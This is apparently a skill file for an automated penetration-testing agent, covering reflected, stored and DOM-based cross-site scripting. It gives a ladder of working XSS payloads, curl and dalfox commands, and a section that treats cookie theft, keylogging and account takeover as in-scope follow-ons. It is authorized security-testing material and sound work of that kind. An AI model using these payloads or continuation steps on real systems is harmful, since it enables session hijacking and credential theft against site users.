---
name: vuln-xss
description: "Find and prove Cross-Site Scripting: map which parameters reflect input and in what context (HTML body, attribute, JS string, URL), climb a context-appropriate payload ladder that renders the engagement marker, then check stored and DOM-based sinks. Proof-first: marker payloads prove execution by default; session or credential theft continues in scope. Triggers: 'xss', 'cross-site scripting', 'reflected xss', 'stored xss', 'dom xss', 'dom-based xss', 'html injection', 'payload context', 'script injection', 'dalfox'."
attack: [T1190]
cwe: [CWE-79]
wstg: [WSTG-INPV-01, WSTG-INPV-02]
last_reviewed: 2026-12-15
risk: medium
intensity: [stealth, balanced, aggressive]
---

# Cross-Site Scripting — Reflected, Stored, and DOM

Covers the XSS family: **reflected** (input echoed into the immediate
response), **stored** (input persisted and rendered later), and **DOM-based**
(client-side JS moving data from a source to a sink). Detection and
marker-rendering PoCs only — anything touching other users' sessions or
credentials is in scope (see Continuation).

Not covered here: SSTI (`vuln-ssti`, M5), WAF/CSP evasion (`waf-bypass`, M5).

## Preconditions

- Engagement initialized (`engagement-start`); target in `scope.txt`
- `engagement-conventions` read — marker is `pwned-<engagement_id>` from `metadata.json`
- Requires the `kratos-tools` container (M2+ - start it with `.\kratos.ps1 up`)
- Authenticated access noted where relevant — stored-XSS surfaces (profile fields, comments, tickets) usually sit behind auth; capture a session for the test account
- Parameter inventory from `recon-web` (plus `arjun` hidden params); crawled JS assets available for the Phase 4 DOM review

## Phases

### Phase 1 — Reflection mapping

Purpose: learn WHICH params echo input and WHERE the echo lands — context
decides the payload.

Probe each candidate param with a unique benign token, then locate the token
in the response:

```bash
# host level: ONE PowerShell-safe line; outer quotes always single
docker exec kratos-tools bash -lc 'mkdir -p /workspace/logs/vuln-xss'
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/search?q=xzq42" | tee /workspace/logs/vuln-xss/reflect-q.txt | grep -n xzq42'
```

A `grep` hit → reflected; no hit → param not echoed, drop it. Classify each
hit's context:

| Context | Token lands… | Breakout requirement |
|---|---|---|
| HTML body | between tags | inject a new tag |
| attribute | inside `value="…"` | close the quote and the tag |
| JS string | inside `var s = "…"` | close the string/statement (or end the script block) |
| URL | inside `href="…"` | `javascript:` scheme where the sink allows |

Note how the token arrives: raw, HTML-encoded (`&lt;`), or stripped — an
encoded echo is reflection, not XSS. Header check — CSP and filter headers
shape payload choice:

```bash
docker exec kratos-tools bash -lc 'curl -s -D - -o /dev/null "https://TARGET/search?q=xzq42" | tee /workspace/logs/vuln-xss/headers.txt'
```

### Phase 2 — Context-appropriate payload ladder (marker first)

Every rung renders only the marker. Pick the rung matching the Phase 1
context; stop at the first that executes.

| Rung | Context | Payload (raw) |
|---|---|---|
| 1 | HTML body / new tag | `<script>document.write('pwned-<id>')</script>` |
| 2 | attribute / event handler | `"><img src=x onerror=alert('pwned-<id>')>` |
| 3 | JS string | `'-alert('pwned-<id>')-'` |
| 4 | URL sink | `javascript:alert('pwned-<id>')` |

Transport is URL-encoded — single quotes travel as `%27`:

```bash
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/search?q=%3Cscript%3Edocument.write%28%27pwned-ENGID%27%29%3C%2Fscript%3E" | tee /workspace/logs/vuln-xss/rung-1.txt'
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/search?q=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%27pwned-ENGID%27%29%3E" | tee /workspace/logs/vuln-xss/rung-2.txt'
```

Interpretation: curl proves the payload reaches the page **unencoded**;
execution is confirmed in a browser — load the same URL in your own session
and observe the marker (written text or alert dialog). A screenshot is the
execution proof.

Automated pass — dalfox URL mode over confirmed-reflective params:

```bash
docker exec kratos-tools bash -lc 'dalfox url "https://TARGET/search?q=xzq42" | tee /workspace/logs/vuln-xss/dalfox-pass.txt'
```

Intensity:

| Setting | stealth | balanced | aggressive |
|---|---|---|---|
| approach | manual ladder only | + dalfox on reflective params | + dalfox across the full param inventory |
| request pacing | 1 rps + jitter | ~10 rps | guard ceiling (auto-backoff) |

### Phase 3 — Stored XSS

Purpose: prove persistence and find the render location — without leaving
live payloads for other users.

1. Map input→output: submit the plain marker text `pwned-<engagement_id>` into the candidate field (comment, profile, filename) and locate where it renders — which page, whose view
2. Verify YOUR OWN view renders it — never wait for or rely on another user triggering it
3. Submit the context-matched rung for that render location; confirm it executes in your own session
4. Remove/reset the field immediately after evidence capture — stored payloads must not stay live beyond the confirmation
5. Note whether the render location is self-view only or shared (other users / admins) — shared rendering is what raises severity

### Phase 4 — DOM XSS (source → sink)

Purpose: find client-side flows where attacker-controllable sources reach
dangerous sinks.

Source→sink review of the JS saved during recon — grep crawled JS for sink
patterns (adjust the path to wherever recon wrote it):

```bash
docker exec kratos-tools bash -lc 'grep -rnE "document\.write|innerHTML|insertAdjacentHTML|eval\(|setTimeout\(|\.html\(" /workspace/logs/recon-web/js | tee /workspace/logs/vuln-xss/dom-sinks.txt'
```

For each sink, trace backwards to a source — `location.hash`,
`location.search`, `postMessage`, `document.referrer`. Deliver the marker
through that source in your own browser (e.g. `https://TARGET/app#` carrying
the rung-2 payload URL-encoded); the fragment never reaches the server, so
curl cannot prove this class — execution in your browser is the proof.
dalfox URL mode automates the DOM-aware pass:

```bash
docker exec kratos-tools bash -lc 'dalfox url "https://TARGET/app" | tee /workspace/logs/vuln-xss/dalfox-dom.txt'
```

### Phase 5 — Confirm and capture

Re-run the winning payload once for determinism; capture the request/response
pair and the browser screenshot showing the marker executing. Note blocked
variants (encoded / stripped / 403) — they feed `waf-bypass` (M5) and the CSP
finding.

## Expected output

- Response body contains the payload unencoded at the reflection point (curl-level proof)
- Browser renders the marker: `pwned-<engagement_id>` written to the page or shown in an alert (execution proof)
- Stored: marker renders on a later load of your own session; payload rung executes there
- DOM: marker executes when the source carries it; sink list narrowed to source-reachable ones
- Common failure: payload returned HTML-encoded (`&lt;script&gt;`) → reflection exists but not XSS in that context — try other contexts/params and record the encoding as a negative result

## Evidence

`evidence/vuln-xss-<param>/` under `.pentest/engagement/<target-slug>/`:

- `request.txt` / `response.txt` — the delivering HTTP pair
- `dalfox.log` — raw dalfox output from `logs/vuln-xss/`
- `screenshot.png` — marker executing in the browser — captured MANUALLY by the operator until Playwright automation lands (M2)
- `README.md` — context, payload rung, CSP/header notes, stored-field lifecycle (set → verified → removed)

`findings.md` entry per conventions — severity: reflected param XSS typically
Low–Medium; stored in a shared view High; DOM depends on sink and exposure.

## PoC

**Marker payloads only, by default:**

- `<script>document.write('pwned-<engagement_id>')</script>` — marker written to the page
- `<img src=x onerror=alert('pwned-<engagement_id>')>` — marker via event handler
- Marker first: the executing payload proves it. Cookie access, keylogging and stored payloads continue in scope with rollback recorded.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Cookie / session token theft | `vuln-auth-session` (analysis) | in scope + blast radius noted |
| Credential capture (login overlay, keylogging) | in scope | in scope + blast radius noted + contracted approval for user-affecting payloads |
| Chaining into account takeover | `creds-*` / `ad-*` (M5) | in scope + blast radius noted |
| Payloads blocked by WAF/CSP | `waf-bypass` (M5) | none — routing only, still marker PoCs |

Continue past the marker when the finding needs it and the target is in scope: token replay,
session takeover and CSRF-equivalent actions are available under the continuation conditions. The
victim is a controlled account or the operator; a real user is refused.

## Next phase

- → `waf-bypass` (M5) when payloads are filtered or CSP blocks execution
- → `report-generation` when testing wraps
- → routes above continue when the target set is in scope; record blast radius before writes or mass enumeration

## Definition of done

- [ ] Parameter reflection context mapped; context-appropriate marker executes; stored/DOM checks evidenced.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Marker PoCs only by default; session/credential theft needs continuation; CSP/sanitizer context may need mature payloads; headless differs.

## References

- PortSwigger — Cross-site scripting: https://portswigger.net/web-security/cross-site-scripting
- PortSwigger — DOM-based XSS: https://portswigger.net/web-security/cross-site-scripting/dom-based
- OWASP — Cross Site Scripting: https://owasp.org/www-community/attacks/xss/
- dalfox — documentation: https://github.com/hahwul/dalfox
- red-book Web Pentesting (further reading, not copied): https://red.infiltr8.io/redbook/web-pentesting/
